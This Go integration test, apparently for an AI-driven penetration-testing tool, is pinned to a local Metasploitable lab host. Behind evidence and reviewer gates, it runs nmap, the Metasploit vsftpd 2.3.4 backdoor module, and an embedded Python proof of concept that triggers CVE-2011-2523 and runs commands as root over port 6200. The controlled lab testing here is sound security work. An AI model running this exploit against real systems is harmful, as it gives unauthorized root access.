package tools_test

import (
	"context"
	"encoding/json"
	"fmt"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"caesar-osm/modules/audit"
	"caesar-osm/modules/blackboard"
	"caesar-osm/modules/config"
	"caesar-osm/modules/evidence"
	"caesar-osm/modules/execution"
	"caesar-osm/modules/loop"
	"caesar-osm/modules/osexec"
	"caesar-osm/modules/scope"
	"caesar-osm/modules/tools"
)

const metasploitableTarget = "172.18.0.2"

var metasploitableRunDir = strings.TrimSpace(os.Getenv("OSM_METASPLOITABLE_RUN_DIR"))

// TestMetasploitableGatedExploitationPaths is deliberately pinned to the
// confirmed local lab target. It is opt-in so ordinary unit runs never touch
// a target. Both exploit paths run only after recorded evidence passes the
// Evidence Gate and the configured independent Reviewer concurs.
func TestMetasploitableGatedExploitationPaths(t *testing.T) {
	if got := strings.TrimSpace(os.Getenv("OSM_METASPLOITABLE_TARGET")); got == "" {
		t.Skip("set OSM_METASPLOITABLE_TARGET=172.18.0.2 for the confirmed local lab acceptance test")
	} else if got != metasploitableTarget {
		t.Fatalf("integration test is pinned to %s, got %s", metasploitableTarget, got)
	}
	if metasploitableRunDir == "" {
		t.Fatal("set OSM_METASPLOITABLE_RUN_DIR to a new, empty path; acceptance artifacts are never overwritten")
	}
	if err := os.Mkdir(metasploitableRunDir, 0o700); err != nil {
		t.Fatalf("create fresh acceptance run directory (choose a new path; existing artifacts are preserved): %v", err)
	}
	work := filepath.Join(metasploitableRunDir, "workspace")
	home := filepath.Join(metasploitableRunDir, "jail-home")
	if err := os.MkdirAll(work, 0o700); err != nil {
		t.Fatal(err)
	}
	if err := os.MkdirAll(home, 0o700); err != nil {
		t.Fatal(err)
	}

	sc, err := scope.Parse(metasploitableTarget)
	if err != nil {
		t.Fatal(err)
	}
	pol := scope.NewPolicy(sc, scope.SourceUser)
	journal, err := execution.NewFileJournal(filepath.Join(metasploitableRunDir, "execution-journal.jsonl"))
	if err != nil {
		t.Fatal(err)
	}
	al, err := audit.Open(filepath.Join(metasploitableRunDir, "audit.jsonl"), filepath.Join(metasploitableRunDir, "kill"))
	if err != nil {
		t.Fatal(err)
	}
	defer al.Close()
	state := blackboard.New(filepath.Join(metasploitableRunDir, "state.json"), "vsftpd 2.3.4 controlled validation", metasploitableTarget, []string{metasploitableTarget})
	tl := &tools.Tools{
		Box:               tools.Box{Dir: work, Home: home, Net: true, Policy: pol, Timeout: 3 * time.Minute},
		Extra:             &tools.Extra{RunDir: metasploitableRunDir, Investigation: "metasploitable-final-acceptance"},
		ExecutionObserver: journal,
	}
	tl.BindScopePolicy(pol)
	osEngine, err := tl.EnableOSEngine()
	if err != nil {
		t.Fatalf("network jail is unavailable; refusing target integration: %v", err)
	}
	defer osEngine.Close()

	ctx, cancel := context.WithTimeout(context.Background(), 4*time.Minute)
	defer cancel()

	serviceCmd := []string{"-n", "-Pn", "-sT", "-sV", "--version-light", "-p", "21", metasploitableTarget}
	serviceReq, _ := json.Marshal(map[string]any{"command": "nmap", "args": serviceCmd, "timeout_seconds": 90})
	serviceResult := tl.Call(ctx, "os_exec", string(serviceReq))
	serviceExec, _ := parseOSExecResult(t, serviceResult)
	if serviceExec.ExitCode != 0 || !strings.Contains(serviceExec.Stdout, "vsftpd 2.3.4") {
		t.Fatalf("expected target service/version match, result=%+v", serviceExec)
	}
	serviceID := recordAcceptanceExec(t, state, "os_exec", "nmap "+strings.Join(serviceCmd, " "), serviceExec.Stdout+serviceExec.Stderr, serviceResult.Ran, serviceResult.Exit, sc.String())

	info, err := tools.GetModuleMetadata(ctx, "exploit/unix/ftp/vsftpd_234_backdoor")
	if err != nil {
		t.Fatalf("read local Metasploit module metadata: %v", err)
	}
	infoJSON, _ := json.MarshalIndent(info, "", "  ")
	if !strings.Contains(strings.ToLower(info.Name), "vsftpd") || !strings.EqualFold(info.CVE, "CVE-2011-2523") {
		t.Fatalf("module metadata did not establish the expected vulnerability match: %+v", info)
	}
	infoID := recordAcceptanceExec(t, state, "msf_info", info.ID, string(infoJSON), true, 0, sc.String())

	obs := state.Obs()
	versionGate := evidence.Check("vsftpd 2.3.4", obs, strings.Contains)
	cveGate := evidence.Check("CVE-2011-2523", obs, strings.Contains)
	if !versionGate.OK || !cveGate.OK {
		t.Fatalf("Evidence Gate rejected the service/module evidence: version=%+v cve=%+v", versionGate, cveGate)
	}
	if err := state.Save(); err != nil {
		t.Fatalf("persist pre-exploitation evidence: %v", err)
	}

	configPath, err := config.DefaultPath()
	if err != nil {
		t.Fatalf("resolve configured Reviewer provider: %v", err)
	}
	cfg, err := config.Load(configPath)
	if err != nil {
		t.Fatalf("load configured Reviewer provider (exploitation remains gated): %v", err)
	}
	gateway, _, _, err := cfg.BuildGateway(nil, nil)
	if err != nil {
		t.Fatalf("initialize configured Reviewer: %v", err)
	}
	claim := "The authorized target 172.18.0.2 exposes vsftpd 2.3.4 on TCP/21, and the local Metasploit module exploit/unix/ftp/vsftpd_234_backdoor identifies the release as the CVE-2011-2523 command-execution backdoor; a controlled validation is version-matched."
	reviewer := (&loop.Engine{State: state, Audit: al, Gateway: gateway,
		Cfg: loop.Config{Reviewer: loop.ReviewerConfig{Mode: loop.ReviewerModeAll}}}).ReviewClaim(ctx, claim, []string{serviceID, infoID}, "critical", 0.95)
	reviewerBytes, _ := json.MarshalIndent(reviewer, "", "  ")
	if err := os.WriteFile(filepath.Join(metasploitableRunDir, "reviewer.json"), reviewerBytes, 0o600); err != nil {
		t.Fatal(err)
	}
	if !reviewer.Concurred || reviewer.Status != "concurred" {
		writeMetasploitableReport(t, serviceExec.Stdout, string(infoJSON), string(reviewerBytes), "BLOCKED", "BLOCKED", "Reviewer did not concur: "+reviewer.Status+" — "+reviewer.Reason, "")
		t.Fatalf("Reviewer gate did not concur; no exploitation path ran: %+v", reviewer)
	}

	// Path A: CAESAR's real msf_exec tool invokes msfconsole inside the scoped
	// network jail. The module is limited to this host and FTP/21; any secondary
	// connection remains confined to the same target IP.
	if loaded := tl.Call(ctx, "load", `{"name":"metasploit"}`); !strings.Contains(loaded.Out, "loaded metasploit") {
		t.Fatalf("load CAESAR Metasploit tools: %+v", loaded)
	}
	msfArgs, _ := json.Marshal(map[string]any{
		"module":  "exploit/unix/ftp/vsftpd_234_backdoor",
		"options": map[string]string{"RHOSTS": metasploitableTarget, "RPORT": "21", "TARGET": "1"},
		"payload": "cmd/unix/interact",
	})
	// A fresh per-run HOME makes Metasploit build its local metadata cache on
	// first launch. Allow that bounded startup before evaluating whether the
	// exploit created a session; the shorter 20-second cap expired during setup.
	tl.Box.Timeout = 60 * time.Second
	msfResult := tl.Call(ctx, "msf_exec", string(msfArgs))
	tl.Box.Timeout = 3 * time.Minute
	_ = recordAcceptanceExec(t, state, "msf_exec", msfResult.Input, msfResult.Out, msfResult.Ran, msfResult.Exit, sc.String())
	msfStatus := "FAILED"
	if msfResult.Ran && strings.Contains(strings.ToLower(msfResult.Out), "command shell session") && strings.Contains(strings.ToLower(msfResult.Out), "opened") {
		msfStatus = "SUCCESS"
	} else if msfResult.Blocked != "" || !msfResult.Ran {
		msfStatus = "BLOCKED"
	}

	// Path B is separately authored from the FTP protocol behavior and captured
	// service evidence; it does not invoke or reuse Metasploit's implementation.
	poc := `import socket,sys,time
target=sys.argv[1]
ftp=socket.create_connection((target,21),timeout=5)
banner=ftp.recv(1024)
print('FTP_BANNER='+banner.decode('latin1','replace').strip())
ftp.sendall(b'USER caesar_acceptance:)\r\n')
try: print('FTP_REPLY='+ftp.recv(1024).decode('latin1','replace').strip())
except OSError as e: print('FTP_REPLY_ERROR='+str(e))
ftp.sendall(b'PASS caesar-acceptance\r\n')
ftp.close()
time.sleep(0.5)
shell=socket.create_connection((target,6200),timeout=5)
shell.settimeout(2)
shell.sendall(b'id; uname -a; exit\n')
parts=[]
while True:
 try:
  data=shell.recv(4096)
  if not data: break
  parts.append(data)
 except socket.timeout: break
shell.close()
print('SHELL_OUTPUT_BEGIN')
print(b''.join(parts).decode('latin1','replace'))
print('SHELL_OUTPUT_END')`
	pocPath := filepath.Join(metasploitableRunDir, "agent_vsftpd_poc.py")
	if err := os.WriteFile(pocPath, []byte(poc+"\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	boxPoC := filepath.Join(work, "agent_vsftpd_poc.py")
	if err := os.WriteFile(boxPoC, []byte(poc+"\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	pocReq, _ := json.Marshal(map[string]any{"command": "python3", "args": []string{boxPoC, metasploitableTarget}, "timeout_seconds": 20})
	pocResult := tl.Call(ctx, "os_exec", string(pocReq))
	pocExec, _ := parseOSExecResult(t, pocResult)
	pocStatus := "FAILED"
	if pocResult.Ran && pocExec.ExitCode == 0 && strings.Contains(pocExec.Stdout, "uid=0(") && strings.Contains(pocExec.Stdout, "SHELL_OUTPUT_END") {
		pocStatus = "SUCCESS"
	} else if pocResult.Blocked != "" || !pocResult.Ran {
		pocStatus = "BLOCKED"
	}
	_ = recordAcceptanceExec(t, state, "os_exec", "python3 agent_vsftpd_poc.py "+metasploitableTarget, pocExec.Stdout+pocExec.Stderr, pocResult.Ran, pocExec.ExitCode, sc.String())
	if err := state.Save(); err != nil {
		t.Fatalf("persist exploit path evidence: %v", err)
	}

	limitations := fmt.Sprintf("Both paths were attempted independently after Evidence Gate and Reviewer concurrence. Metasploit status: %s; agent PoC status: %s. ", msfStatus, pocStatus)
	if msfStatus == "SUCCESS" {
		limitations += "Metasploit reported a command shell session before its bounded execution window ended. "
	} else {
		limitations += "Metasploit did not report a command shell session before it exited or its bounded execution window ended. "
	}
	if pocStatus == "SUCCESS" {
		limitations += "The independent PoC captured uid=0(root). "
	}
	limitations += "The PoC source and raw outputs are persisted in this run directory."
	msfOutputPath := filepath.Join(metasploitableRunDir, "metasploit-output.txt")
	pocOutputPath := filepath.Join(metasploitableRunDir, "agent-poc-output.txt")
	if err := os.WriteFile(msfOutputPath, []byte(msfResult.Out), 0o600); err != nil {
		t.Fatal(err)
	}
	pocOutput := pocExec.Stdout + pocExec.Stderr
	if err := os.WriteFile(pocOutputPath, []byte(pocOutput), 0o600); err != nil {
		t.Fatal(err)
	}
	writeMetasploitableReport(t, serviceExec.Stdout, string(infoJSON), string(reviewerBytes), msfStatus, pocStatus,
		limitations, fmt.Sprintf("Metasploit output:\n%s\n\nAgent PoC source:\n%s\n\nAgent PoC output:\n%s", msfResult.Out, poc, pocOutput))
	t.Logf("Metasploit=%s PoC=%s reviewer=%s run_dir=%s", msfStatus, pocStatus, reviewer.Status, metasploitableRunDir)
	if msfStatus != "SUCCESS" || pocStatus != "SUCCESS" {
		t.Fatalf("both independent paths must succeed for acceptance: Metasploit=%s PoC=%s; outputs at %s", msfStatus, pocStatus, metasploitableRunDir)
	}
}

func parseOSExecResult(t *testing.T, r tools.Result) (osexec.ExecResult, string) {
	t.Helper()
	var execResult osexec.ExecResult
	if err := json.Unmarshal([]byte(r.Out), &execResult); err != nil {
		t.Fatalf("os_exec did not return structured output: %v: %+v", err, r)
	}
	return execResult, r.Out
}

func recordAcceptanceExec(t *testing.T, state *blackboard.State, tool, input, output string, ran bool, exit int, scopeText string) string {
	t.Helper()
	e := state.AddExecForTarget(tool, metasploitableTarget, input, output, ran, scopeText)
	state.SetExecRuntime(e.ID, exit, 0, ran, false)
	return e.ID
}

func writeMetasploitableReport(t *testing.T, discovery, module, reviewer, msfStatus, pocStatus, limitation, exploitDetail string) {
	t.Helper()
	report := fmt.Sprintf(`# CAESAR OSM Metasploitable 2 final acceptance

**Target:** %s

**Authorized TCP/UDP scope:** all ports 1–65535 on this host only

**Service probe in this run:** TCP/21 version detection; no UDP sweep in this test

**Reviewer:** %s

**Metasploit:** %s

**Agent-written PoC:** %s

## Discovery evidence

Command: nmap -n -Pn -sT -sV --version-light -p 21 %s

--- discovery output ---
%s
--- end discovery output ---

## Metasploit module metadata

--- metadata ---
%s
--- end metadata ---

## Independent Reviewer decision

--- reviewer decision ---
%s
--- end reviewer decision ---

## Exploitation comparison

| Path | Status | Evidence |
|---|---|---|
| Metasploit exploit/unix/ftp/vsftpd_234_backdoor | %s | See metasploit-output.txt and execution-journal.jsonl |
| Agent-written Python PoC | %s | Source: agent_vsftpd_poc.py; output: agent-poc-output.txt |

--- exploit outputs and source ---
%s
--- end exploit artifacts ---

## Result and limitations

%s

State, audit, execution journal, reviewer JSON, and PoC artifacts are stored in %s.
`, metasploitableTarget, reviewer, msfStatus, pocStatus, metasploitableTarget, discovery, module, reviewer, msfStatus, pocStatus, exploitDetail, limitation, metasploitableRunDir)
	if err := os.WriteFile(filepath.Join(metasploitableRunDir, "report.md"), []byte(report), 0o600); err != nil {
		t.Fatal(err)
	}
}
